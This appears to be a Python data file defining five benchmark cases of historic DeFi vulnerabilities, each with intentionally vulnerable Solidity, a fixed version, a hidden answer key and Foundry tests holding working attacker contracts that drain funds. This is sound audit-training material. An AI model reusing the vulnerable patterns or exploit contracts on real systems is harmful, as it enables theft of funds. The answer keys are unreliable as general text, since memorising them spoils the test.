# Specs group A: access / reentrancy family (5 cases)

COMMON_META = dict(scope="defi", confidence="high", source="DeFiHackLabs / SWC registry")

CASES = []

# ---------------------------------------------------------------- 1 reentrancy
CASES.append(dict(
    **COMMON_META,
    slug="dao-reentrancy", year=2016, month=6,
    title="The DAO: reentrancy via CEI violation in withdraw()",
    chain="ethereum", protocol_type=["vault", "other"],
    cls="reentrancy.cei-violation", secondary=["reentrancy.cross-function"],
    impact_class=["loss-of-funds", "theft"], severity="critical", loss_usd=60000000,
    incident_date="2016-06-17",
    root_cause="withdraw() sends Ether to msg.sender before zeroing balances[msg.sender]; the recipient's fallback re-enters withdraw() while the stale balance is still credited, so one deposit is paid out repeatedly.",
    vulnerable_pattern="External call precedes the state update that debits the caller (violates checks-effects-interactions).",
    preconditions=["Contract holds withdrawable Ether", "Recipient can execute code (contract) and re-enter"],
    attack_steps=["Deposit the minimum balance", "Call withdraw()", "In the receive/fallback hook call withdraw() again before the first returns", "Repeat until the pool is drained"],
    fix="Zero balances[msg.sender] before the external call, and/or add a reentrancy guard mutex.",
    detection=dict(
        code_signals=["call{value:} to msg.sender before balance write", "state mutation after external call"],
        grep=["call{value:", ".call(", "balances[msg.sender] = 0"],
        invariants=["sum(balances) == address(this).balance"],
        questions=["Is the caller's balance debited before the external call?", "Can the recipient re-enter?"],
    ),
    references=["https://swcregistry.io/docs/SWC-107", "https://github.com/crytic/not-so-smart-contracts"],
    tags=["reentrancy", "dao", "classic"],
    fix_commit_or_ref="The DAO hard fork / SWC-107 pattern",
    notes="Faithful EtherStore-style reproduction of the CEI violation that defined the class; not byte-identical to The DAO bytecode.",
    vuln_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract Protocol {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 bal = balances[msg.sender];
        require(bal > 0, "no balance");
        (bool ok, ) = msg.sender.call{value: bal}("");
        require(ok, "send failed");
        balances[msg.sender] = 0;
    }
}
""",
    fixed_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract Protocol {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 bal = balances[msg.sender];
        require(bal > 0, "no balance");
        balances[msg.sender] = 0;
        (bool ok, ) = msg.sender.call{value: bal}("");
        require(ok, "send failed");
    }
}
""",
    known_bug="""# Known bug (hidden from solvers)

Class: reentrancy.cei-violation

Defect: `withdraw()` performs the external Ether transfer to `msg.sender`
before setting `balances[msg.sender] = 0`. A contract recipient can re-enter
`withdraw()` from its `receive()` hook and be paid its balance again while the
stored balance is still non-zero.

Impact: total loss of the contract's Ether.

Fix: apply checks-effects-interactions (zero the balance before the call).
""",
    test_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../src/Protocol.sol";

contract ReentrantAttacker {
    Protocol p;
    uint256 depth;

    constructor(Protocol _p) payable {
        p = _p;
    }

    function attack() external {
        p.deposit{value: 1 ether}();
        p.withdraw();
    }

    receive() external payable {
        if (depth < 1) {
            depth++;
            p.withdraw();
        }
    }
}

contract InvariantTest is Test {
    function test_AttackBlocked() public {
        Protocol p = new Protocol();
        address victim = address(0xBEEF);
        vm.deal(victim, 1 ether);
        vm.prank(victim);
        p.deposit{value: 1 ether}();

        ReentrantAttacker a = new ReentrantAttacker(p);
        vm.deal(address(a), 1 ether);
        uint256 start = address(a).balance;

        try a.attack() {} catch {}

        uint256 profit = address(a).balance - start;
        assertEq(profit, 0, "attacker extracted protocol funds via reentrancy");
    }
}
""",
))

# ------------------------------------------------------- 2 missing modifier
CASES.append(dict(
    **COMMON_META,
    slug="rubixi-missing-modifier", year=2016, month=6,
    title="Rubixi: privileged withdrawAll() lacked an owner check",
    chain="ethereum", protocol_type=["vault", "other"],
    cls="access.missing-modifier", secondary=["access.owner-takeover"],
    impact_class=["loss-of-funds", "theft"], severity="critical", loss_usd=None,
    incident_date="2016-06-01",
    root_cause="A function intended to be owner-only (withdrawAll) carries no access control, so any external account can call it and sweep the contract balance to itself.",
    vulnerable_pattern="Privileged state-changing function with no onlyOwner / role check.",
    preconditions=["Contract holds funds", "Function is externally callable by anyone"],
    attack_steps=["Call the unprotected withdraw function", "Receive the entire contract balance"],
    fix="Add an owner check (onlyOwner) or remove the function.",
    detection=dict(
        code_signals=["public/external function transferring balance without modifier"],
        grep=["withdrawAll", "transfer(address(this).balance)", "onlyOwner"],
        invariants=["only owner can move pooled funds"],
        questions=["Who is allowed to call functions that move contract funds?"],
    ),
    references=["https://swcregistry.io/docs/SWC-105", "https://github.com/SunWeb3Sec/DeFiHackLabs"],
    tags=["access-control", "modifier"],
    fix_commit_or_ref="SWC-105 unprotected function",
    notes="Rubixi (Fountain) 2016 is the canonical real-world case of a mis-renamed/absent access modifier; reproduced faithfully at the pattern level.",
    vuln_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract Protocol {
    address public owner;
    mapping(address => uint256) public balances;

    constructor() {
        owner = msg.sender;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdrawAll() external {
        payable(msg.sender).transfer(address(this).balance);
    }
}
""",
    fixed_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract Protocol {
    address public owner;
    mapping(address => uint256) public balances;

    constructor() {
        owner = msg.sender;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdrawAll() external {
        require(msg.sender == owner, "not owner");
        payable(msg.sender).transfer(address(this).balance);
    }
}
""",
    known_bug="""# Known bug (hidden from solvers)

Class: access.missing-modifier

Defect: `withdrawAll()` transfers the whole contract balance to `msg.sender`
with no owner/role check. Any account can drain it.
""",
    test_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../src/Protocol.sol";

contract Drainer {
    Protocol p;

    constructor(Protocol _p) {
        p = _p;
    }

    function attack() external {
        p.withdrawAll();
    }

    receive() external payable {}
}

contract InvariantTest is Test {
    function test_AttackBlocked() public {
        Protocol p = new Protocol();
        address victim = address(0xBEEF);
        vm.deal(victim, 1 ether);
        vm.prank(victim);
        p.deposit{value: 1 ether}();

        Drainer d = new Drainer(p);
        uint256 start = address(d).balance;
        try d.attack() {} catch {}

        assertEq(address(d).balance, start, "attacker drained protocol via unprotected withdrawAll");
    }
}
""",
))

# --------------------------------------------------- 3 unprotected init
CASES.append(dict(
    **COMMON_META,
    slug="parity-unprotected-init", year=2017, month=11,
    title="Parity Wallet: public initWallet() let anyone become owner",
    chain="ethereum", protocol_type=["wallet", "infra"],
    cls="access.unprotected-init", secondary=["access.owner-takeover"],
    impact_class=["freeze", "loss-of-funds"], severity="critical", loss_usd=30000000,
    incident_date="2017-11-06",
    root_cause="initWallet() is externally callable and lacks an 'already initialised' guard; an attacker calls it to set themselves as owner of a library/wallet whose storage was never initialised, then invokes owner-only logic.",
    vulnerable_pattern="Initializer callable after deployment with no one-time guard.",
    preconditions=["Deployed contract with uninitialised owner", "Public initializer"],
    attack_steps=["Call initWallet(attacker)", "Call an owner-only function to seize control or drain"],
    fix="Guard the initializer (require(!initialized)) and initialise in the constructor.",
    detection=dict(
        code_signals=["external init*/initialize* function writing owner", "no initialized flag"],
        grep=["function init", "owner =", "initialized"],
        invariants=["constructor sets owner; owner immutable thereafter"],
        questions=["Can initialize() be called by an arbitrary account?"],
    ),
    references=["https://github.com/SunWeb3Sec/DeFiHackLabs/blob/main/src/test/2017-11/Parity_kill_exp.sol",
                "https://swcregistry.io/docs/SWC-118"],
    tags=["access-control", "initializer", "parity"],
    fix_commit_or_ref="Parity wallet 2017-11 patch (onlyInitialized guard)",
    notes="Models the Parity initWallet takeover. The real exploit used delegatecall+selfdestruct; here the takeover is demonstrated with an owner-only drain (EIP-6780 makes selfdestruct non-effective on already-deployed code).",
    vuln_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract Protocol {
    address public owner;
    bool public initialized;

    function initWallet(address _owner) external {
        owner = _owner;
        initialized = true;
    }

    function emergencyDrain() external {
        require(msg.sender == owner, "not owner");
        payable(owner).transfer(address(this).balance);
    }

    receive() external payable {}
}
""",
    fixed_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract Protocol {
    address public owner;
    bool public initialized;

    constructor() {
        owner = msg.sender;
        initialized = true;
    }

    function initWallet(address _owner) external {
        require(!initialized, "already initialized");
        owner = _owner;
        initialized = true;
    }

    function emergencyDrain() external {
        require(msg.sender == owner, "not owner");
        payable(owner).transfer(address(this).balance);
    }

    receive() external payable {}
}
""",
    known_bug="""# Known bug (hidden from solvers)

Class: access.unprotected-init

Defect: `initWallet()` is public and has no `require(!initialized)` guard, and
the constructor does not set `initialized`. Any account can call it to become
`owner`, then call `emergencyDrain()` (owner-only) to take the balance.
""",
    test_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../src/Protocol.sol";

contract Hijacker {
    Protocol p;

    constructor(Protocol _p) {
        p = _p;
    }

    function attack() external {
        p.initWallet(address(this));
        p.emergencyDrain();
    }

    receive() external payable {}
}

contract InvariantTest is Test {
    function test_AttackBlocked() public {
        Protocol p = new Protocol();
        vm.deal(address(p), 1 ether);

        Hijacker h = new Hijacker(p);
        uint256 start = address(h).balance;
        try h.attack() {} catch {}

        assertEq(address(h).balance, start, "attacker took ownership via unprotected initWallet");
    }
}
""",
))

# --------------------------------------------- 4 proxy storage collision
CASES.append(dict(
    **COMMON_META,
    slug="parity-proxy-storage-collision", year=2017, month=7,
    title="Parity Wallet: proxy/delegate storage slot collision",
    chain="ethereum", protocol_type=["wallet", "infra"],
    cls="access.proxy-storage-collision", secondary=["access.upgrade-authorization"],
    impact_class=["loss-of-funds", "theft"], severity="critical", loss_usd=32000000,
    incident_date="2017-07-19",
    root_cause="The proxy stores its implementation pointer in slot 0; the delegate library's first state variable is also slot 0. Calling a delegate function that writes its slot 0 overwrites the proxy's implementation pointer, letting an attacker point it at malicious code.",
    vulnerable_pattern="Proxy and implementation declare storage at colliding slots (slot 0 reused).",
    preconditions=["Proxy delegatecalls into a contract whose storage layout overlaps", "Delegate exposes a function writing its first slot"],
    attack_steps=["Call the delegate function that writes slot 0 with the attacker's malicious address", "Proxy implementation pointer is now malicious", "Invoke the proxy to run the malicious code and drain"],
    fix="Use collision-resistant (EIP-1967) slots for proxy metadata so delegate storage writes cannot touch it.",
    detection=dict(
        code_signals=["proxy state var at slot 0", "delegatecall to upgradeable implementation", "shared storage layout"],
        grep=["slot 0", "implementation", "delegatecall", "sstore"],
        invariants=["proxy metadata slots are never writable by delegate code"],
        questions=["Do proxy and implementation storage layouts collide?"],
    ),
    references=["https://github.com/SunWeb3Sec/DeFiHackLabs/blob/main/src/test/2017-07/Parity_first_hack_exp.sol",
                "https://eips.ethereum.org/EIPS/eip-1967"],
    tags=["proxy", "storage-collision", "parity"],
    fix_commit_or_ref="EIP-1967 unstructured storage slots",
    notes="Faithful minimal reproduction of the slot-0 collision; real Parity used the WalletLibrary with the same root cause.",
    vuln_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract Delegate {
    address public owner;   // slot 0 -- collides with Protocol.implementation
    address public pending; // slot 1

    function setOwner(address o) external {
        owner = o;
    }
}

contract Protocol {
    address public implementation; // slot 0
    address public owner;          // slot 1

    constructor(address impl_) {
        implementation = impl_;
        owner = msg.sender;
    }

    function upgradeTo(address impl_) external {
        require(msg.sender == owner, "not owner");
        implementation = impl_;
    }

    fallback() external payable {
        _delegate(implementation);
    }

    receive() external payable {}

    function _delegate(address impl) internal {
        assembly {
            calldatacopy(0, 0, calldatasize())
            let r := delegatecall(gas(), impl, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch r
            case 0 { revert(0, returndatasize()) }
            default { return(0, returndatasize()) }
        }
    }
}
""",
    fixed_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract Delegate {
    address public owner;   // slot 0
    address public pending; // slot 1

    function setOwner(address o) external {
        owner = o;
    }
}

contract Protocol {
    // EIP-1967-style unstructured slots: delegate writes to slot 0/1 cannot reach these.
    bytes32 private constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
    bytes32 private constant OWNER_SLOT = 0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103;

    constructor(address impl_) {
        assembly {
            sstore(IMPL_SLOT, impl_)
            sstore(OWNER_SLOT, caller())
        }
    }

    function owner() public view returns (address o) {
        assembly { o := sload(OWNER_SLOT) }
    }

    function implementation() public view returns (address i) {
        assembly { i := sload(IMPL_SLOT) }
    }

    function upgradeTo(address impl_) external {
        require(msg.sender == owner(), "not owner");
        assembly { sstore(IMPL_SLOT, impl_) }
    }

    fallback() external payable {
        address impl;
        assembly { impl := sload(IMPL_SLOT) }
        _delegate(impl);
    }

    receive() external payable {}

    function _delegate(address impl) internal {
        assembly {
            calldatacopy(0, 0, calldatasize())
            let r := delegatecall(gas(), impl, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch r
            case 0 { revert(0, returndatasize()) }
            default { return(0, returndatasize()) }
        }
    }
}
""",
    known_bug="""# Known bug (hidden from solvers)

Class: access.proxy-storage-collision

Defect: `Protocol` stores `implementation` at slot 0, but the delegate contract
`Delegate` declares `owner` at slot 0. Calling `setOwner(...)` through the proxy
delegatecalls Delegate, which writes slot 0 and therefore overwrites the proxy's
implementation pointer. The attacker then sets it to a malicious contract and
drains the proxy's balance.
""",
    test_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../src/Protocol.sol";

contract Evil {
    function pwn() external {
        payable(msg.sender).transfer(address(this).balance);
    }
}

contract ProxyAttacker {
    Protocol p;
    Evil evil;

    constructor(Protocol _p, Evil _e) {
        p = _p;
        evil = _e;
    }

    function attack() external {
        (bool ok, ) = address(p).call(abi.encodeWithSignature("setOwner(address)", address(evil)));
        require(ok, "setOwner failed");
        (bool ok2, ) = address(p).call(abi.encodeWithSignature("pwn()"));
        require(ok2, "pwn failed");
    }

    receive() external payable {}
}

contract InvariantTest is Test {
    function test_AttackBlocked() public {
        Delegate d = new Delegate();
        Protocol p = new Protocol(address(d));
        vm.deal(address(p), 1 ether);

        ProxyAttacker a = new ProxyAttacker(p, new Evil());
        uint256 start = address(a).balance;
        try a.attack() {} catch {}

        assertEq(address(a).balance, start, "storage collision let attacker overwrite implementation and drain");
    }
}
""",
))

# --------------------------------------------- 5 delegatecall injection
CASES.append(dict(
    **COMMON_META,
    slug="poly-network-delegatecall-injection", year=2021, month=8,
    title="Poly Network: attacker-controlled delegatecall in privileged executor",
    chain="ethereum", protocol_type=["bridge", "infra"],
    cls="access.delegatecall-injection", secondary=["access.role-bypass"],
    impact_class=["loss-of-funds", "theft"], severity="critical", loss_usd=611000000,
    incident_date="2021-08-10",
    root_cause="A privileged function executes an arbitrary (target,data) delegatecall without restricting the target to trusted code; an attacker supplies a malicious contract whose function runs in the protocol's storage context and transfers its balance.",
    vulnerable_pattern="delegatecall(target, data) where target/data are caller-controlled and unchecked.",
    preconditions=["Protocol exposes a delegatecall primitive to an attacker-reachable path", "Protocol holds funds"],
    attack_steps=["Craft a malicious contract with a function that sends address(this).balance to the caller", "Invoke the executor with that target", "Funds move from the protocol to the attacker"],
    fix="Remove arbitrary delegatecall or restrict the target to a whitelist of trusted modules.",
    detection=dict(
        code_signals=["delegatecall to a parameter address", "no whitelist on target"],
        grep=["delegatecall(", "function execute("],
        invariants=["delegatecall targets are from a fixed trusted set"],
        questions=["Can a caller choose the delegatecall target?"],
    ),
    references=["https://rekt.news/polynetwork-rekt/",
                "https://github.com/SunWeb3Sec/DeFiHackLabs/blob/main/src/test/2021-08/PolyNetwork_exp.sol"],
    tags=["delegatecall", "bridge", "poly"],
    fix_commit_or_ref="Poly Network 2021 patch (restricted keeper/target)",
    notes="Models Poly Network's unprotected cross-chain executor primitive; the real bug abused the EthCrossChainManager keeper flow.",
    vuln_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract Evil {
    function pwn() external {
        payable(msg.sender).transfer(address(this).balance);
    }
}

contract Protocol {
    address public owner;

    constructor() {
        owner = msg.sender;
    }

    function deposit() external payable {}

    function execute(address target, bytes calldata data) external {
        (bool ok, ) = target.delegatecall(data);
        require(ok, "exec failed");
    }

    receive() external payable {}
}
""",
    fixed_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract Evil {
    function pwn() external {
        payable(msg.sender).transfer(address(this).balance);
    }
}

contract Protocol {
    address public owner;
    mapping(address => bool) public allowedTarget;

    constructor() {
        owner = msg.sender;
    }

    function deposit() external payable {}

    function execute(address target, bytes calldata data) external {
        require(msg.sender == owner, "not owner");
        require(allowedTarget[target], "target not allowed");
        (bool ok, ) = target.delegatecall(data);
        require(ok, "exec failed");
    }

    receive() external payable {}
}
""",
    known_bug="""# Known bug (hidden from solvers)

Class: access.delegatecall-injection

Defect: `execute(target, data)` performs `target.delegatecall(data)` with a
fully caller-controlled target and no authentication or whitelist. An attacker
passes a contract whose function transfers `address(this).balance` (the
protocol's balance, because of delegatecall context) to the caller.
""",
    test_src="""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../src/Protocol.sol";

contract DcallAttacker {
    Protocol p;
    Evil e;

    constructor(Protocol _p, Evil _e) {
        p = _p;
        e = _e;
    }

    function attack() external {
        p.execute(address(e), abi.encodeWithSignature("pwn()"));
    }

    receive() external payable {}
}

contract InvariantTest is Test {
    function test_AttackBlocked() public {
        Protocol p = new Protocol();
        vm.deal(address(p), 1 ether);

        DcallAttacker a = new DcallAttacker(p, new Evil());
        uint256 start = address(a).balance;
        try a.attack() {} catch {}

        assertEq(address(a).balance, start, "arbitrary delegatecall drained protocol");
    }
}
""",
))
